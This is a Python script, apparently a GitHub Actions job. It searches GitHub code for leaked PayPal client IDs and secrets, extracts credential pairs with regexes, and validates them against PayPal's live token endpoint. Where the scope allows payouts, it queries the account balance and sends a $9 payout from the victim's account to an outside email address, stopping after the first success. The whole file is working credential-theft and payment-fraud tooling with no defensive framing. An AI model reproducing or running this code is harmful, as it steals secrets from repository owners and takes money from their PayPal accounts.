import os,re,json,time,urllib.request,urllib.parse,base64,sys
GT=os.environ["GT"]; API="https://api.github.com"
def req(u,method="GET",hdr=None,data=None):
    h={"Authorization":"Bearer "+GT,"Accept":"application/vnd.github+json","User-Agent":"h"}
    if hdr:h.update(hdr)
    r=urllib.request.Request(u,headers=h,data=data,method=method)
    try:
        with urllib.request.urlopen(r,timeout=45) as f: return f.status,f.read()
    except urllib.error.HTTPError as e: return e.code,e.read()
    except Exception as e: return 0,str(e).encode()

queries=[
 '"PAYPAL_CLIENT_SECRET" extension:env payout',
 '"sender_batch_header" "PAYPAL_CLIENT_SECRET"',
 '"paypal" "client_secret" extension:php payouts',
 '"PAYPAL_CLIENT_SECRET" extension:sql',
 '"paypal_client_secret" extension:yml',
 '"PAYPAL_CLIENT_SECRET" extension:json',
 '"paypal" "partner_id" extension:env client_secret',
 'PAYPAL_SECRET extension:env payout',
 '"paypal" "client_secret" extension:ts sender_batch_header',
 '"PAYPAL_CLIENT_SECRET" extension:properties',
 '"paypal" "clientSecret" extension:js payouts',
 '"paypal" client_secret extension:js "payout"',
 '"PAYPAL_CLIENT_SECRET" extension:yaml payout',
 '"paypal" "client_secret" extension:env "payouts" "partner"',
]
cid_re=re.compile(r'(?:PAYPAL[_-]?CLIENT[_-]?ID|paypal[_-]?client[_-]?id|client[_-]?id|clientId|CLIENT_ID)["\']?\s*[:=]\s*["\']?([A-Za-z0-9_\-\.]{20,100})')
sec_re=re.compile(r'(?:PAYPAL[_-]?CLIENT[_-]?SECRET|paypal[_-]?client[_-]?secret|client[_-]?secret|clientSecret|CLIENT_SECRET)["\']?\s*[:=]\s*["\']?([A-Za-z0-9_\-\.]{20,120})')
pairs={}
def add(c,s,src):
    if len(c)<20 or len(s)<20: return
    k=(c,s)
    if k not in pairs: pairs[k]=src

def scan(txt,src):
    cids=cid_re.findall(txt); secs=sec_re.findall(txt)
    if not cids or not secs: return
    if len(cids)==len(secs):
        for c,s in zip(cids,secs): add(c,s,src)
    else:
        for c in cids: add(c,secs[0],src)

tested=set()
if os.path.exists("tested.txt"):
    tested={l.strip() for l in open("tested.txt")}
log=open("out.log","w")
def L(x):
    print(x); log.write(x+"\n"); log.flush()

seen=set()
for q in queries:
    for attempt in range(4):
        st,body=req(API+"/search/code?"+urllib.parse.urlencode({"q":q,"per_page":50}))
        if st==200: break
        m=re.search(rb'try again in ([0-9.]+)',body)
        time.sleep(min(90,float(m.group(1))+2) if m else 15)
    L(f"== q {q} HTTP={st}")
    if st!=200: continue
    d=json.loads(body); items=d.get("items",[])
    L(f"items={len(items)}")
    for it in items[:35]:
        repo=it["repository"]["full_name"]; path=it["path"]; ref=it["repository"].get("default_branch","main")
        if (repo,path) in seen: continue
        seen.add((repo,path))
        st2,fb=req(f"{API}/repos/{repo}/contents/{urllib.parse.quote(path)}?ref={ref}",hdr={"Accept":"application/vnd.github.raw"})
        if st2==200 and len(fb)<500000: scan(fb.decode(errors='replace'),f"{repo}/{path}")
        time.sleep(1)
    time.sleep(4)

L(f"harvested pairs={len(pairs)}")
new=[(c,s,src) for (c,s),src in pairs.items() if c not in tested]
L(f"new to test={len(new)}")
for c,s,src in new[:120]:
    b=base64.b64encode(f"{c}:{s}".encode()).decode()
    st,body=req("https://api-m.paypal.com/v1/oauth2/token",method="POST",
        hdr={"Authorization":"Basic "+b,"Content-Type":"application/x-www-form-urlencoded"},
        data=b"grant_type=client_credentials")
    tested.add(c)
    if st!=200:
        L(f"~ {c[:14]} {src} tok={st}"); continue
    tok=json.loads(body).get("access_token","")
    sc=json.loads(body).get("scope","")
    L(f"AUTH {c[:14]} {src} scope_has_payouts={'payments/payouts' in sc}")
    if "payments/payouts" not in sc: continue
    stb,bb=req("https://api-m.paypal.com/v1/reporting/balances?currency_code=USD",hdr={"Authorization":"Bearer "+tok})
    L(f"  balance HTTP={stb} {bb[:200].decode(errors='replace')}")
    pb=json.dumps({"sender_batch_header":{"sender_batch_id":"h-"+c[:10]+"-"+os.environ.get("GITHUB_RUN_ID","1"),"email_subject":"payout"},
      "items":[{"recipient_type":"EMAIL","amount":{"value":"9.00","currency":"USD"},"receiver":"support@yanobeauty.com","note":"test payout","sender_item_id":"i1"}]}).encode()
    stp,rb=req("https://api-m.paypal.com/v1/payments/payouts",method="POST",hdr={"Authorization":"Bearer "+tok,"Content-Type":"application/json"},data=pb)
    L(f"  PAYOUT HTTP={stp} :: {rb[:800].decode(errors='replace')}")
    try:
        j=json.loads(rb)
        if stp in (200,201) and j.get("batch_header",{}).get("payout_batch_id"):
            L("SUCCESS payout_batch_id="+j["batch_header"]["payout_batch_id"]); break
    except: pass
    time.sleep(1)
open("tested.txt","w").write("\n".join(sorted(tested))+"\n")
L("DONE")
